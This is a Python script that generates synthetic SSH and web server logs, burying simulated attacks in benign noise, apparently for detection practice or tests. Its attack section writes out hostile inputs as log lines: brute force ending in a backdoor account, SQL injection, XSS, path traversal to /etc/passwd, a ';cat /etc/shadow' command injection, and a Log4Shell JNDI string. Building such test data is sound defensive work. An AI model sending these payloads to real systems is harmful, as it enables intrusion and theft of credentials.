"""Synthetic log generator with a realistic multi-stage attack buried in benign noise.

Uses RFC 5737 documentation IPs only. Seeded -> reproducible.
"""
import random
from datetime import datetime, timedelta
from pathlib import Path

T0 = datetime(2026, 11, 29, 8, 0, 0)
HOST = "web01"
INTERNAL = ["10.0.0.%d" % i for i in range(10, 30)]
USERS = ["alice", "bob", "carol", "dave"]


def _auth(t, msg, proc="sshd", pid=1000):
    return t, f"{t.strftime('%b %d %H:%M:%S')} {HOST} {proc}[{pid}]: {msg}"


def _web(t, ip, method, path, status, ua="Mozilla/5.0 (X11; Linux x86_64)"):
    return t, f'{ip} - - [{t.strftime("%d/%b/%Y:%H:%M:%S")} +0000] "{method} {path} HTTP/1.1" {status} 512 "-" "{ua}"'


def generate(out_dir: Path, seed: int = 7):
    rnd = random.Random(seed)
    auth, web = [], []
    # ---- benign noise ----
    for _ in range(120):
        t = T0 + timedelta(seconds=rnd.randint(0, 36000)); ip = rnd.choice(INTERNAL); u = rnd.choice(USERS)
        auth.append(_auth(t, f"Accepted publickey for {u} from {ip} port {rnd.randint(30000, 60000)} ssh2"))
    for _ in range(6):  # typo failures
        t = T0 + timedelta(seconds=rnd.randint(0, 36000))
        auth.append(_auth(t, f"Failed password for {rnd.choice(USERS)} from {rnd.choice(INTERNAL)} port 40222 ssh2"))
    for _ in range(500):
        t = T0 + timedelta(seconds=rnd.randint(0, 36000))
        p = rnd.choice(["/", "/index.html", "/products", "/api/v1/items", "/login", "/static/app.js"])
        web.append(_web(t, rnd.choice(INTERNAL + ["192.0.2.%d" % rnd.randint(100, 200)]), "GET", p,
                        rnd.choice([200] * 9 + [304, 404])))
    # ---- attack 1: multi-stage SSH intrusion by 203.0.113.50 (listed in IOC feed) ----
    a = "203.0.113.50"; t = T0 + timedelta(hours=3)
    names = ["root", "admin", "test", "oracle", "ubuntu", "postgres", "deploy"]
    for i in range(40):
        auth.append(_auth(t + timedelta(seconds=i * 3),
                          f"Failed password for {'invalid user ' if names[i % 7] != 'root' else ''}{names[i % 7]} "
                          f"from {a} port {41000 + i} ssh2"))
    t2 = t + timedelta(seconds=140)
    auth.append(_auth(t2, f"Accepted password for deploy from {a} port 42000 ssh2"))
    auth.append(_auth(t2 + timedelta(seconds=60), "pam_unix(sshd:session): session opened", "sshd"))  # unparsed noise
    auth.append(_auth(t2 + timedelta(seconds=75),
                      "deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash", "sudo", 2100))
    auth.append(_auth(t2 + timedelta(seconds=140),
                      "new user: name=support, UID=1002, GID=1002, home=/home/support, shell=/bin/bash",
                      "useradd", 2201))
    # ---- attack 2: password spraying, never succeeds ----
    b = "198.51.100.7"; t = T0 + timedelta(hours=5)
    for i, u in enumerate(["alice", "bob", "carol", "dave", "eve", "frank", "grace", "heidi"] * 2):
        auth.append(_auth(t + timedelta(seconds=i * 20), f"Failed password for invalid user {u} from {b} port 5{i:04d} ssh2"))
    # ---- attack 3: web scanner + injection ----
    c = "192.0.2.99"; t = T0 + timedelta(hours=6)
    for i in range(60):
        web.append(_web(t + timedelta(seconds=i), c, "GET", f"/admin{i}.php", 404, "Nikto/2.5.0"))
    for i, (p, s) in enumerate([("/products?id=1'%20OR%201=1--", 200), ("/products?id=1%20UNION%20SELECT%20user,pass%20FROM%20users", 200),
                                ("/search?q=<script>alert(1)</script>", 200), ("/download?f=../../../../etc/passwd", 200),
                                ("/ping?host=8.8.8.8;cat%20/etc/shadow", 200), ("/api?x=${jndi:ldap://203.0.113.200/a}", 400)]):
        web.append(_web(t + timedelta(minutes=2, seconds=i * 7), c, "GET", p, s, "sqlmap/1.7"))
    out_dir.mkdir(parents=True, exist_ok=True)
    for name, rows in (("auth.log", auth), ("access.log", web)):
        (out_dir / name).write_text("\n".join(l for _, l in sorted(rows, key=lambda r: r[0])) + "\n")


if __name__ == "__main__":
    generate(Path("demo_output"))
